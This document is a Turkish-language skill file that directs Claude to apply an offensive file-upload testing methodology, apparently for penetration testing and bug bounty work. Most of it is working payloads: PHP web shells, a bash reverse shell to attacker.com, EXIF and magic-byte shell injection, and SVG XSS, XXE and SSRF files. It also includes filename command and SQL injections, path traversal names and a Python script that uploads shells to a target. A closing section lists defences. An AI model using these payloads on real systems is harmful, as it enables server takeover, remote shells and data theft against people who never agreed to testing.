---
name: offensive-file-upload
description: "Dosya yükleme zafiyet kopya kâğıdı: MIME type bypass, uzantı bypass, magic byte manipülasyonu, dosya adlarında path traversal, SVG/HTML yüklemeyle stored XSS, sunucu tarafı işleme saldırıları ve race condition'lar. Web uygulaması penetrasyon testinde veya bug bounty'de dosya yükleme endpoint'lerinin değerlendirilmesi için kullanılır."
---

# SKILL: Dosya Yükleme Zafiyetleri

## Metadata
- **Skill Name**: file-upload
- **Folder**: offensive-file-upload
- **Source**: https://github.com/SnailSploit/offensive-checklist/blob/main/file-upload.md

## Açıklama
Dosya yükleme zafiyetleri kopya kâğıdı: MIME type bypass, uzantı bypass, magic byte manipülasyonu, dosya adlarında path traversal, SVG/HTML yüklemeyle stored XSS, sunucu tarafı işleme saldırıları ve race condition'lar. Web uygulaması penetrasyon testinde veya bug bounty'de dosya yükleme endpoint'lerinin değerlendirilmesi için kullanın.

## Tetik İfadeleri
Konu aşağıdakilerden herhangi birini içeriyorsa bu skill'i kullanın:
`file upload, MIME bypass, extension bypass, magic byte, path traversal upload, SVG XSS, polyglot, upload bypass, malicious upload, web shell upload`

## Claude Talimatları

Bu skill aktifken:
1. Aşağıdaki tam metodolojiyi operasyonel kontrol listeniz olarak yükleyin ve uygulayın
2. Kullanıcı aksini belirtmedikçe adımları sırayla izleyin
3. Her teknik için güncel hedef/bağlama uygulanabilirliğini göz önünde bulundurun
4. Hangi kontrol listesi maddelerinin tamamlandığını takip edin
5. Bulgulara dayalı sonraki adımları önerin

---

## Tam Metodoloji

# Dosya Yükleme Zafiyetleri

## Mekanizmalar

```mermaid
flowchart TD
    A[File Upload Vulnerabilities] --> B[Insufficient File Type Validation]
    A --> C[Improper Extension Handling]
    A --> D[Inadequate File Content Analysis]
    A --> E[Unsafe File Storage]
    A --> F[File Operation Mishandling]
    A --> G[Directory Traversal]
    A --> H[Race Conditions]

    B --> I[Remote Code Execution]
    C --> I
    D --> J[Client-Side Attacks]
    E --> I
    F --> K[Denial of Service]
    G --> L[Arbitrary File Access]
    H --> I
```

Dosya yükleme zafiyetleri, web uygulamaları dosyaları uygun doğrulama, filtreleme
ve işleme mekanizmalarını uygulamadan yüklemeye izin verdiğinde doğar.
Bu zafiyetler, basit web defacement'ten uzaktan kod yürütme üzerinden sunucunun
tam ele geçirilmesine kadar pek çok saldırıya yol açabilir.

Dosya yükleme zafiyetlerinin ardındaki temel teknik sorunlar:

- **Yetersiz Dosya Tipi Doğrulaması**: Yüklenen dosyaların gerçek içerik/tipini düzgün doğrulamama
- **Hatalı Uzantı İşleme**: Tehlikeli dosya uzantılarını kısıtlamama veya kolay atlatmalara izin verme
- **Yetersiz Dosya İçerik Analizi**: Salt uzantıya veya content-type'a güvenip gerçek dosya içeriğini kontrol etmeme
- **Güvensiz Dosya Saklama**: Dosyaları çalıştırılabilir dizinlerde veya tehlikeli izinlerle saklama
- **Dosya Operasyonlarının Hatalı İşlenmesi**: Yükleme sürecinde dosya işlemlerini güvenli şekilde gerçekleştirmeme
- **Directory Traversal Zafiyetleri**: Yükleme yollarının manipülasyona izin verilmesi
- **Race Condition'lar**: Yüklenen dosyaların doğrulanması ve taşınması sırasındaki zamanlama sorunları
- **Arşiv Çıkartma Kusurları**: ZIP veya TAR gibi arşiv formatlarının güvensiz işlemesi (symlink suistimali, Zip Slip)

Dosya yükleme zafiyetleri çeşitli yükleme işlevi desenlerinde ortaya çıkabilir:

- **Profil Fotoğrafı Yüklemeleri**: kullanıcı profillerde ve sosyal medyada yaygın
- **Doküman Depoları**: Dosya paylaşım servisleri ve doküman yönetim sistemleri
- **Medya Yüklemeleri**: Görsel, video ve ses yükleyicileri
- **Toplu İçe Aktarma Özellikleri**: CSV, XML ve diğer veri içe aktarma işlevleri
- **İçerik Yönetim Sistemleri**: Şablonlar, plugin'ler, temalar ve medya kütüphaneleri

## Av (Hunt)

### Dosya Yükleme Zafiyetlerini Belirleme

#### Hedef Keşfi

1. **Dosya Yükleme İşlevlerini Haritala**:
   - Profil fotoğrafı yüklemeleri
   - Doküman/ek yükleme
   - İçe/dışa aktarma özellikleri
   - Medya galerileri
   - CMS admin bölümleri
   - Yedekleme/geri yükleme özellikleri
   - Avatar/görsel yüklemeleri

2. **Yükleme İşleme Desenlerini Belirle**:
   - İstemci tarafı doğrulama desenleri (JavaScript kontrolleri)
   - Sunucu tarafında doğrulama desenlerini belirle
   - UI'de belirtilen dosya tipi kısıtları
   - Dosya tipleriyle ilgili hata mesajları

3. **Test Ön Koşulları**:
   - Test dosyalarının toplanması (çeşitli formatlar)
   - İstek kesme proxy'si (Burp Suite, ZAP)
   - Testte yürütme için web shell'leri
   - Manipülasyon için MIME-type araçları
   - Doğrulamak için hazır containerized/sandboxed dönüştürücüler (örn. bwrap/seccomp profilleri)

#### Test Metodolojileri

1. **Temel Dosya Yükleme Testi**:
   - Beklenen standart dosyaların yüklenmesini test edin (baseline)
   - Çalıştırılabilir dosya tiplerinin yüklenmeye çalışılması (PHP, ASP, JSP vs.)
   - Yükleme sırasında content-type header'ların değiştirilmesi
   - İstemci tarafı doğrulama sonrası dosya uzantısı değiştirme

2. **Uzantı Tabanlı Test**:
   - Web shell'ler için alternatif uzantıları test et:
     ```
     .php, .php3, .php4, .php5, .phtml, .phar, .phpt, .pht, .phps, .php2, .php6, .php7, .inc, .shtml, .pgif
     .asp, .aspx, .ashx, .asmx, .cer, .asa
     .jsp, .jspx, .jsw, .jsv, .jspf
     .cfm, .cfml, .cfc, .dbm (Coldfusion)
     .pl, .py, .rb, .cgi
     ```
   - Çift uzantı testi:
     ```
     file.jpg.php
     file.php.jpg
     file.php.jpeg
     file.php%00.jpg  # Null byte (older versions)
     file.php%20.jpg  # URL encoded space
     file.php%0d%0a.jpg # CRLF injection
     file.php.blah123jpg # If regex is weak
     ```
   - Case sensitivity bypass'ı test et:
     ```
     file.PhP
     file.Php5
     file.AspX
     file.pHp
     file.pHP5
     file.PhAr
     ```
   - Son karakter/sınırlayıcı testi:
     ```
     file.php.....
     file.php/
     file.php.\
     file.php. # Trailing dot (Windows specific)
     file.php%20 # Trailing space
     file.php%09 # Trailing tab
     file.php%0a # Trailing newline
     file.php%0d # Trailing carriage return
     file.php::$DATA # NTFS Alternate Data Stream (Windows specific)
     file. # No extension
     .html # Just extension
     ```
   - Dosya adı manipülasyonunu test et:
     ```
     # Try to cut extension with max filename length limit
     # Try empty filename: .php
     # Send filename parameter twice: filename="allowed.jpg";filename="shell.php"
     ```

3. **Content-Type Testi**:
   - MIME doğrulamasını atlamak için Content-Type header'ı değiştir:
     ```
     Content-Type: image/jpeg  # actual file is PHP
     Content-Type: image/png   # actual file is PHP
     Content-Type: image/gif   # actual file is PHP
     Content-Type: application/x-php  # declared as image/jpeg when sent
     ```
   - Diğer Content-Type manipülasyonları:
     ```
     # Remove Content-Type header entirely
     # Send Content-Type twice with allowed/disallowed values
     ```

4. **Magic Byte Sahteciliği**:
   - Doğrulama magic baytlarına dayanıyorsa, kötü niyetli dosya içeriğine izinli bir tipin
   geçerli magic baytlarını öne ekle:

   ```
   # Example: Add GIF header to a PHP shell
   GIF89a;<?php system($_GET['cmd']); ?>
   ```

5. **Polyglot Dosya Testi**:
   - Polyglot dosyaları oluştur ve test et (birden fazla formatta geçerli)
     ```
     GIFAR files (GIF + RAR)
     Valid Image + PHP code in EXIF metadata
     PDF + PHP code
     SVG + JavaScript for XSS
     ```
   - bkz. [@dan_crowley'in konuşması](http://goo.gl/pquXC2) ve [@angealbertini research](https://github.com/abzcoding/Notes/blob/master/pentest/corkami.com)

6. **Yol ve Dosya Adı Suistimali Testi**:
   - Dosya adında path traversal testi:
     ```
     filename=../../../../etc/passwd
     filename=/etc/passwd
     filename=\\attacker-site.com\file.png # UNC Path (Windows specific, may trigger SMB connection)
     ```
   - Dosya adı üzerinden enjeksiyon test et (filename güvenli olmayan şekilde işleniyorsa):
     ```
     filename=a$(whoami)z.png # Command Injection
     filename=a`whoami`z.png  # Command Injection
     filename="a';select+sleep(10);--z.png" # SQL Injection
     filename=https://internal.service/data # SSRF attempt
     ```
   - Büyük dosya adıyla DoS test et (örn. 255+ karakter).

7. **Arşiv Testi (Zip/Tar)**:
   - **Zip Slip**: `../../tmp/shell.php` gibi path traversal içeren arşivler oluşturun.
   - **Symlink Suistimali**: Hassas dosyalar için arşivlerde symlink koyun (`ln -s /etc/passwd link.txt`).
   - **Tar İzinleri Suistimali**: Sınırlayıcı üst dir izinli (`chmod 300`) ama izinli alt dir (`chmod 700`) symlink içeren tar oluşturun.
   - Zip wrapper ile LFI erişimi test et: `site.com/path?page=zip://path/to/uploaded/file.zip%23shell.php`

8. **ImageMagick Testi**:
   - Sunucu görsel işlemek için ImageMagick kullanıyorsa SSRF, LFI, RCE (örn. ImageTragick CVE'leri) gibi zafiyetleri test et.
   - Detaylar için "Etki Senaryoları -> ImageMagick Zafiyetleri" bölümüne bakın.

9. **Üçüncü Taraf Kütüphane Testi**:
   - Yükleme işlemede kullanılan kütüphaneleri zafiyetlere karşı kontrol et (örn. ExifTool CVE-2021-22204).

10. **Race Condition Testi**:
    - **Dosya Yükleme Yarışı**: Yükleme başlatıldıktan hemen sonra yüklenen dosyanın yolunu hızla isteyin; doğrulama/silme öncesi erişmeyi deneyin.
    - **URL Tabanlı Yükleme Yarışı**: URL üzerinden yükleme yapılıyorsa, sunucu fetch/doğrulama yaparken geçici yerel kopya yolunu hızla isteyin.
    - **HTTP/2 Multiplex Smuggling**: Doğrulamayı veya boyut sınırlarını atlamak için eşzamanlı stream yükleme kullanıp doğrulanmamış chunk'ları serpiştirin.
    - **Geçici yol okumaları**: move/scan bitmeden geçici yükleme yollarına erişmeyi deneyin.

11. **HTTP Range İstekleriyle SSRF**:
    - URL üzerinden yükleme yapıyorsanız, indirilen parçaların bir kısmını indirme parçalarının bir kısmını iç sunuculara yönlendirmek için `Range` header'larını manipüle etmeyi deneyin.

### Atlatma Teknikleri

```mermaid
mindmap
  root((Bypass Techniques))
    Client-Side
      Disable JavaScript
      Request Interception
      Extension Manipulation
      MIME-Type Manipulation
    Server-Side
      Metadata Injection
      Image Content Manipulation
      Polyglot Techniques
      Path Traversal
      DenyList Bypass
      Magic Byte Forging
      Windows Specific Bypasses (. and ADS)
```

#### İstemci Tarafı Doğrulama Atlatmaları

1. **JavaScript'i Devre Dışı Bırakma**:
   - İstemci tarafı kontrolleri atlamak için JavaScript'i devre dışı bırak
   - DOM'u modifiye etmek için tarayıcı geliştirici araçlarını kullan

2. **İstek Kesme**:
   - Burp Suite veya ZAP ile yükleme isteklerini kesin ve değiştirin
   - Dosya parametresini post-validation'dan sonra değiştir

3. **Uzantı Manipülasyonu Teknikleri**:

```
# Null byte injection (for PHP < 5.3.4)
shell.php%00.jpg
shell.php\x00.jpg

# Using alternate representations
shell.php.....
shell.php;.jpg
shell.php::$DATA.jpg

# Manipulating request content
1. Upload legitimate image
2. Intercept request
3. Replace file content with shell while keeping filename
```

4. **MIME-Type Manipülasyonu**:
   - Beklenen tipi eşleştirmek için Content-Type header'ı değiştir
   - Dosyayı geçerli format gibi göstermek için dosya imzası/magic baytlarını değiştir

#### Sunucu Tarafı Doğrulama Atlatmaları

1. **Metadata Enjeksiyonu**:
   - Görsel metadata'sına (EXIF) kod enjekte et:

   ```
   exiftool -Comment="<?php system(\$_GET['cmd']); ?>" payload.jpg
   ```

2. **Görsel İçerik Manipülasyonu**:
   - Sunucu tarafı kodu içeren görüntüler oluştur

   ```
   # PHP code in GIF file
   GIF89a;
   <?php system($_GET['cmd']); ?>
   ```

3. **İleri Polyglot Teknikleri**:
   - Birden fazla formatta geçerli dosyalar oluştur

   ```
   # Valid JPG and PHP
   Create JPG with PHP code after the image data
   Add PHP code to EXIF data
   ```

4. **Yükleme Konumlarında Path Traversal**:

   ```
   filename=../../../tmp/shell.php
   filename=..%2f..%2f..%2ftmp%2fshell.php
   filename=../../etc/passwd/logo.png # Example LFI attempt
   filename=\\attacker-site.com\file.png # UNC Path (Windows specific)
   ```

5. **Yaygın DenyList Bypass'ı**:

   ```
   escape "/" with "\/" or "//" with "\/\/"
   try single "/" instead of "//"
   remove http i.e. "continue=//google.com"
   "/\/\" , "|/" , "/%09/"
   encode, slashes
   "./" CHANGE TO "..//"
   "../" CHANGE TO "....//"
   "/" CHANGE TO "//"
   filename=..%2f..%2f..%2ftmp%2fshell.php
   # Check IIS specific extensions if applicable
   filename=shell.cer
   filename=shell.asa
   # Windows specific bypasses
   filename=shell.aspx. # Trailing dot
   filename=shell.php::$DATA # Alternate Data Stream (ADS)
   filename=shell.php:.jpg # ADS confusion
   ```

6. **GIF Yorum Bypass**:
   - Payload'i GIF yorumlarının içine enjekte edin.

   ```
   GIF89a/*<svg/onload=alert(1)>*/=alert(document.domain)//;
   ```

7. **Magic Byte Sahteciliği (Forging)**:
   - Kötü niyetli dosya içeriğinin başına izinli bir dosya tipinin magic baytlarını ekle.
   ```
   # Example: GIF header + PHP shell
   GIF89a;
   <?php echo 'Magic Byte Bypass'; phpinfo(); ?>
   ```

## Zafiyetler

### Yaygın Dosya Yükleme Zafiyeti Desenleri

```mermaid
graph TD
    A[File Upload Vulnerabilities] --> B[Implementation-Specific]
    A --> C[Impact Scenarios]

    B --> D[CMS Upload Vulnerabilities]
    B --> E[Framework Upload Vulnerabilities]
    B --> F[Language-Specific Vulnerabilities]

    C --> G[RCE]
    C --> H[XSS]
    C --> I[SSRF]
    C --> J[DoS]
    C --> K[LFI]
```

#### Uygulamaya Özgü Zafiyetler

1. **CMS Yükleme Zafiyetleri**:
   - **WordPress**: Plugin ve tema yükleyicileri
     ```
     Upload plugin ZIP with malicious PHP files
     SVG uploads with XSS in media library
     ```
   - **Drupal**: Modül kurulumları
     ```
     Malicious module installation via admin panel
     ```
   - **Joomla**: Şablon yüklemeleri
     ```
     Malicious template installation
     ```

2. **Framework Yükleme Zafiyetleri**:
   - **PHP**: Çalışır durumda framework'lerde dosya yükleme işleme
     ```
     Laravel file upload middleware bypass
     CodeIgniter upload library misconfiguration
     ```
   - **Java**: Spring MVC dosya yükleme handler'ları
     ```
     Spring MultipartResolver misconfiguration
     ```
   - **ASP.NET**: Dosya yükleme bileşenleri
     ```
     ASP.NET FileUpload control misconfiguration
     ```

3. **Dile Özgü Yükleme Zafiyetleri**:
   - **PHP**: move_uploaded_file() race condition'ları
   - **Java**: Geçici dosya oluşturma zafiyetleri
   - **Node.js**: Express-fileupload zafiyetleri

### Etki Senaryoları

#### Uzantı Etki Matrisi

Yaygın dosya uzantıları ve olası güvenlik etkileri:

- **Web Shell'ler & RCE**:
  - `.php`, `.php3`, `.php4`, `.php5`, `.phtml`, `.phar`, `.phpt`
  - `.asp`, `.aspx`, `.ashx`, `.asmx`, `.asa`, `.cer`, `xamlx` (ASP.NET)
  - `.jsp`, `.jspx`, `.jsw`, `.jsv`, `.jspf` (Java Server Pages)
  - `.cfm`, `.cfml`, `.cfc`, `.dbm` (ColdFusion)
  - `.pl`, `.py`, `.rb`, `.cgi`
  - `.htaccess` (Apache override izin veriyorsa, PHP işlemeyi yeniden yapılandırabilir veya komut çalıştırabilir)
  - `.config` (IIS/ASP.NET için web.config)
- **İstemci Tarafı Saldırılar**:
  - `.svg`: Stored XSS, SSRF, XXE
  - `.gif`: Stored XSS (yorumlarla), SSRF
  - `.html`, `.js`: HTML injection, XSS, Open redirect, Phishing
  - `.wasm`: İstemci tarafı kod yürütme için WebAssembly modülleri
  - `.webp`, `.avif`: Modern görsel formatı parser bug'ları
- **Sunucu Tarafı Saldırılar**:
  - `.csv`: CSV enjeksiyonu (Formula Injection)
  - `.xml`: XXE
  - `.avi`, `.mov`: LFI, SSRF (dış stream/altyazılarla mümkün)
  - `.pdf`, `.pptx`: SSRF, Blind XXE (dış entity/referanslarla)
  - `.zip`: LFI üzerinden RCE (`zip://` wrapper kullanımı), DoS (Zip Bomb), Zip Slip (çıkartma sırasında path traversal)
  - `.scf` (Windows Kısayolu): RCE (UNC yolu üzerinden gezinilirken NTLM hash ifşasını zorlar)
- **Hizmet Reddi (DoS)**:
  - `.png`, `.jpeg`: Pixel flood saldırısı (büyük boyutlu/sıkıştırılmış veri)
  - Büyük dosya adları: `1234...99.png` (örn. > 255 karakter)
  - Zip bomb'ları (yüksek sıkıştırmalı arşivler)
  - Parser kütüphanelerini sömüren dosyalar (ImageTragick, XML bomb'ları)

#### Uzaktan Kod Yürütme (RCE)

- **Web Shell Yükleme**: Sunucuda komut yürütme sağlar
  ```php
  <?php system($_GET['cmd']); ?>
  ```
- **Reverse Shell Dağıtımı**: Kalıcı kontrol sağla
  ```php
  <?php exec("/bin/bash -c 'bash -i >& /dev/tcp/attacker.com/443 0>&1'");?>
  ```

#### Dosya Dahil Etme (File Inclusion) Saldırı Zincirleri

- **Yüklenen Dosyalarla LFI**: Yerel dosya dahil etmeyi yüklemelerle zincirle
  ```
  1. Upload malicious file (e.g., `avatar.jpg` containing PHP code).
  2. Trigger inclusion via LFI vulnerability (e.g., `/?page=../../uploads/avatar.jpg`).
  ```
- **Zip Wrapper ile LFI**:
  ```
  1. Upload malicious file inside a zip (e.g., `archive.zip` containing `shell.php`).
  2. Trigger inclusion: `/?page=zip://uploads/archive.zip%23shell.php`
  ```

#### Yüklenen Dosyalarla XSS

- **SVG Tabanlı XSS**:
  ```xml
  <?xml version="1.0" standalone="no"?>
  <!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
  <svg version="1.1" baseProfile="full" xmlns="http://www.w3.org/2000/svg">
     <rect width="300" height="100" style="fill:rgb(0,0,255);stroke-width:3;stroke:rgb(0,0,0)" />
     <script type="text/javascript">
        alert("XSS via SVG");
     </script>
  </svg>
  ```
- **GIF Yorum XSS**:
  ```
  GIF89a/*<svg/onload=alert(1)>*/=alert(document.domain)//;
  ```
- **HTML/JS Dosya Yüklemeleri**:
  ```html
  <!-- If .html or .js uploads are allowed and rendered -->
  <script>
    alert(document.cookie);
  </script>
  ```
- **Dosya Adı Tabanlı XSS**:
  ```
  filename="<svg onload=alert(1)>.jpg"
  filename="xss.<svg onload=alert(1)>.jpg"
  ```

#### Yüklemelerle SSRF

- **SVG Yüklemelerinde XXE**:
  ```xml
  <?xml version="1.0" standalone="yes"?>
  <!DOCTYPE svg [ <!ENTITY xxe SYSTEM "http://internal.service/resource"> ]>
  <svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1">
     <text font-size="16" x="0" y="16">&xxe;</text>
  </svg>
  ```
- **SVG Image Href SSRF**:
  ```xml
  <?xml version="1.0" encoding="UTF-8" standalone="yes"?>
  <svg xmlns:svg="http://www.w3.org/2000/svg" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="200" height="200">
    <image height="200" width="200" xlink:href="http://internal-metadata-server/latest/meta-data/" />
  </svg>
  ```
- **PDF/PPTX SSRF**: Dış kaynak çekme özelliklerini sömürmek.
- **URL'den Yükleme Özelliği**: Uygulama yükleme için URL sağlamaya izin veriyorsa, iç IP'leri/metadata endpoint'lerini test edin.
- **Dosya Adıyla SSRF**: Dosya adı olarak URL gönderme (`filename=http://internal...`).
- **HTTP Range İstekleriyle SSRF**: URL çekme sırasında `Range` header'ını manipüle etme.

#### Yüklemelerle XXE

- **XML Dosya Yükleme**: `.xml` dosyalarında standart XXE payload'ları.
- **SVG Dosya Yükleme**: Yük SSRF örneği.
- **Excel Dosya Yükleme (`.xlsx`)**: `.xlsx` dosyaları XXE payload koymak için HTML işlenen XML dosyaları içeren zip arşivlerdir.
- **PDF/PPTX Blind XXE**: SSRF gibi, dış entity referansları kullanarak.

#### Yüklemelerle Open Redirect

- **SVG Open Redirect**:
  ```xml
  <?xml version="1.0" encoding="UTF-8" standalone="yes"?>
  <svg onload="window.location='https://attacker.com'" xmlns="http://www.w3.org/2000/svg">
    <rect width="300" height="100"/>
  </svg>
  ```

#### Dosya Adı Üzerinden Komut Enjeksiyonu

- Dosya adı temizlenmeden (unsanitized) shell komutlarında kullanılıyorsa:
  ```
  filename="; sleep 10;.jpg"
  filename="`sleep 10`.jpg"
  filename="$(sleep 10).jpg"
  ```

#### Dosya Adı Üzerinden SQL Enjeksiyonu

- Dosya adı temizlenmeden SQL sorgularındaki kullanılıyorsa:
  ```
  filename="' OR SLEEP(10)-- -.jpg"
  filename="sleep(10)-- -.jpg"
  filename="'sleep(10).jpg" # Different quoting/termination
  ```

#### Hizmet Reddi (DoS)

- **Pixel Flood Saldırısı**: İşleme sırasında aşırı kaynak tüketen özel hazırlanmış görseller yüklemek (örn. [`lottapixel.jpg`](https://github.com/fuzzdb-project/fuzzdb/blob/master/attack/file-upload/malicious-images/lottapixel.jpg)). ([Kaynak](https://github.com/fuzzdb-project/fuzzdb/blob/master/attack/file-upload/malicious-images/lottapixel.jpg))
- **Zip Bomb**: Yüksek sıkıştırılmış, açıldığında ciddi genişleyen arşivleri yüklemek.
- **Büyük Dosya Adı**: Aşırı uzun dosya adları bazen sorunlara veya DoS'a yol açabilir.
- **Parser kütüphanaları sömüren içerik yükleme (örn. ImageTragick, billion laughs XXE).**
- **Güvensiz işleniyorsa `Content-Type: text/html` ile `.eml` dosyaları yükleme.**
- **FFmpeg/Video İşleme**: Video dönüştürücülerinde SSRF/RCE tetiklemek için kötü niyetli metadata veya altyazılı hazırlanmış video dosyaları (`.mp4`, `.avi`, `.mov`) yüklemek.
- **HEIC/AVIF İşleme**: Thumbnail üretiminde libheif/libavif'de parser bug'ları sömürmen.
- **PDF.js Tarayıcı Render**: İstemci tarafı renderer'ları sömüren kötü niyetli form/annotation'lı PDF yüklemek.

#### Ek Saldırı Vektörleri

##### ImageMagick Zafiyetleri

1. SSRF/LFI için .mvg dosyası kullan:

```
push graphic-context
viewbox 0 0 640 480
fill 'url(http://attacker.com/)'
pop graphic-context
```

2. Bellek ifşası için gifoeb çıktı:

```bash
./gifoeb gen 512x512 dump.gif
# Try different extensions:
./gifoeb gen 1123x987 dump.jpg
./gifoeb gen 1123x987 dump.png
# Recover pixels after upload and download:
# for p in previews/*; do ./gifoeb recover $p | strings; done
```

##### WAF Atlatma Teknikleri

1. URL Parameter Manipülasyonu:

```
/?file=xx.php    <- Blocked
/?file===xx.php  <- Bypassed
```

2. Metadata ile Content-Type Manipülasyonu (Başlık):

```bash
exiftool -Comment='<?php echo "<pre>"; system($_GET['cmd']); ?>' shell.jpg
mv shell.jpg shell.php.jpg
```

### Yeni CVE'ler

- **CVE-2024-29510 – Ghostscript ≤ 10.03.0 EPS/JPG RCE**: Görüntü dönüştürmede Ghostscript kullanılıyorsa EPS-in-JPG polyglot ile sömürü.
- **CVE-2024-53677 – Apache Struts S2-067**: RCE'ye götüren multipart yükleme path-traversal.
- **CVE-2024-57169 – SOPlanning ≤ 1.53**: web-root'a keyfi dosya yükleme.
- **CVE-2024-48514 – php-heic-to-jpg ≤ 1.0.5**: Dönüştürme sırasında RCE'ye giden dosya adı sanitization bypass.
- Görsel işleme yığınları (libvips/Sharp, GraphicsMagick/ImageMagick, Ghostscript, pdfium) kritik parser bug'ları almaya devam ediyor; sandbox'lı dönüştürücüler kullanın ve advisories izleyin.
- HEIC/AVIF dönüştürme hatları sıklıkla geçici dosyaları yanlış ele alır ve `Content-Type`/magic byte'lara güvenir.
- Serverless görsel proxy'leri (imgproxy, Thumbor, özel Lambda/Cloud Functions) genellikle uzak URL kaynakları üzerinden SSRF/LFI'ye izin verir.

## Metodolojiler

### Araçlar

#### Dosya Yükleme Zafiyet Testi Araçları

- **Burp Suite**: Content-Type ve istek manipülasyonu, fuzzing için Intruder
- **OWASP ZAP**: Yükleme zafiyetleri için otomatik tarama
- **ExifTool**: Bypass testi için metadata manipülasyonu
- **Weevely**: Web shell üretim aracı
- **Fuxploider**: Dosya yükleme zafiyet tarayıcısı ([GitHub](https://github.com/almandin/fuxploider))
- **Upload Scanner (Burp Extension)**: ([PortSwigger BApp Store](https://portswigger.net/bappstore))
- **FUFF / ffuf / wfuzz**: Dosya yükleme endpoint'leri, uzantılar, parametreler Fuzzing

#### Özel Test Scriptleri

```python
import requests
from requests_toolbelt.multipart.encoder import MultipartEncoder

def test_file_upload(target_url, file_path, file_name, content_type):
    """
    Test file upload with custom parameters
    """
    multipart_data = MultipartEncoder(
        fields={
            'file': (file_name, open(file_path, 'rb'), content_type)
        }
    )

    headers = {
        'Content-Type': multipart_data.content_type
    }

    response = requests.post(target_url, data=multipart_data, headers=headers)

    # Return response for analysis
    return {
        'status_code': response.status_code,
        'response_text': response.text,
        'response_headers': dict(response.headers)
    }

# Example usage:
target = 'https://target.com/upload.php'
test_cases = [
    # Basic tests
    {'path': 'shell.php', 'name': 'legitimate.jpg', 'type': 'image/jpeg'},
    {'path': 'shell.php', 'name': 'shell.php.jpg', 'type': 'image/jpeg'},
    {'path': 'shell.php', 'name': 'shell.php%00.jpg', 'type': 'image/jpeg'},
    {'path': 'shell.php', 'name': 'shell.php%20.jpg', 'type': 'image/jpeg'},
    {'path': 'shell.php', 'name': 'shell.php%0d%0a.jpg', 'type': 'image/jpeg'},
    {'path': 'shell.php', 'name': 'shell.php.blah123jpg', 'type': 'image/jpeg'},
    # Content-type tests
    {'path': 'legitimate.jpg', 'name': 'legitimate.jpg', 'type': 'image/jpeg'},
    {'path': 'shell.php', 'name': 'shell.php', 'type': 'image/jpeg'},
    {'path': 'shell.php', 'name': 'shell.php', 'type': 'image/gif'},
    # Extension tests
    {'path': 'shell.php', 'name': 'shell.phtml', 'type': 'application/x-php'},
    {'path': 'shell.php', 'name': 'shell.PhP', 'type': 'application/x-php'},
    {'path': 'shell.php', 'name': 'shell.php.', 'type': 'application/octet-stream'},
    {'path': 'shell.php', 'name': 'shell.php%20', 'type': 'application/octet-stream'},
]

for test in test_cases:
    result = test_file_upload(target, test['path'], test['name'], test['type'])
    print(f"Testing {test['name']} ({test['type']}): {result['status_code']}")
```

### Test Stratejileri

#### Kapsamlı Dosya Yükleme Test Süreci

1. **Keşif Aşaması**:
   - Tüm dosya yükleme işlevlerini haritala
   - İstemci tarafı ve sunucu tarafı doğrulama desenleri belirle
   - İzinli dosya tipleri ve yükleme kısıtlarını belgele

2. **İlk Test Aşaması**.:
   - Beklenen dosya tipleriyle baseline işlevi test et
   - Basit kısıtlama atlatlarını test et:
     - Uzantı manipülasyonu
     - Content-Type manipülasyonu
     - Basit payload denemeleri

3. **İleri Test Aşaması**:
   - Karmaşık bypass tekniklerini test et:
     - Polyglot dosyalar
     - Metadata enjeksiyonu
     - Race condition'lar
     - Yükleme dizisinde path traversal

4. **Sömürü Aşaması**:
   - Başarılı yüklemelerde kod yürütmesini doğrula
   - Zincirlenmiş saldırı senaryolarını test et
   - Etki ve saldırı zincirlerini belgeleyin

5. **Sömürü Sonrası Test**:
   - Yükleme kalıcılığını test et
   - Yüklenen dosyalar üzerinden erişim kontrolünü test et
   - Kullanıcı bağlamları arasında yüklemelere erişim yeteneğini test et

#### Gerçek Dünya Testi Örnekleri

##### CMS Dosya Yükleme Testi

1. CMS türünü ve sürümünü belirle
2. Dosya yükleme işlevselliğini haritala (plugin'ler, temalar, medya)
3. CMS'ye özgü atlatmaları test et:
   - WordPress: Kötü niyetli PHP içeren plugin kurulumu
   - Drupal: Çalıştırılabilir kod içeren modül yükleme
   - Joomla: Arka kapılı şablon yükleme
4. Kod yürütmesini doğrula

##### Çok Adımlı Bypass Testi

1. Engellenmiş uzantıyla (.php) standart yükleme dene
2. Engelleniyorsa değişiklik tekniklerini dene:
   - Çift uzantılar (.jpg.php)
   - Alternatif uzantılar (.phtml, .php5)
   - Büyük/küçük harf manipülasyonu (.pHP)
3. Hâlâ engelleniyorsa içerik manipülasyonunu dene:
   - Content-Type header'ını değiştir
   - Magic baytları değiştir
   - Polyglot tekniklerini kullan
4. Başarılıysa yürütme yolunu doğrula

##### XSS Testi için SVG Yükleme

1. Kötü niyetli SVG oluştur:

```
   <svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.cookie)"/>
```

2. Hedef siteye yükle
3. Yüklenen SVG'ye doğrudan veya bağlam içinde eriş
4. XSS yürütmesini doğrula

## Düzeltme Önerileri

- **Doğru Doğrulamayı Uygula**:
  - Dosya tipini salt uzantıya bakarak değil, içerik incelemesiyle doğrula
  - Dosya imzası/magic byte kontrolü kullan
  - İzinli dosya tipleri VE uzantıları için allowlist yaklaşımı uygula (Defense in Depth)

- **Çoklu Güvenlik Katmanı Uygula**:
  - İstemci tarafı VE sunucu tarafı doğrulama uygula
  - Content-type doğrulaması VE uzantı doğrulaması kullan
  - Yüklenen dosyaları güvenlik araçlarıyla tara
  - Kullanıcı yüklemeleri için ayrı alan adları veya CDN'ler kullan (XSS riskini azaltır)
  - Yükleme dizinlerine kısıtlayıcı, doğru izinler uygula (yürütmeyi önler)

- **Dosyaları Güvenli Sakla**:
  - Yüklenen dosyaları mümkünse web root dışında sakla
  - Kullanıcı yüklemeleri için ayrı alan adları kullan
  - Yükleme dizinlerinde doğru izinler uygula

- **Yüklenen Dosyaları İşle**:
  - Görsellerdeki metadata'yı kaldır
  - Yüklenen görselleri yeniden kodla/sıkıştır
  - Potansiyel tehlikeli içeriği temizle
  - Sunucunun ürettiği rastgele, tahmin edilemez dosya adları kullan (tahmin etmeyi/üzerine yazmayı önler)
  - Dosya yollarını directory traversal'e karşı doğrula
  - Content Disarm & Reconstruction (CDR): dokümanları ve görselleri saklamadan/teslimden önce güvenilen bir hattan yeniden kodla veya dönüştür.
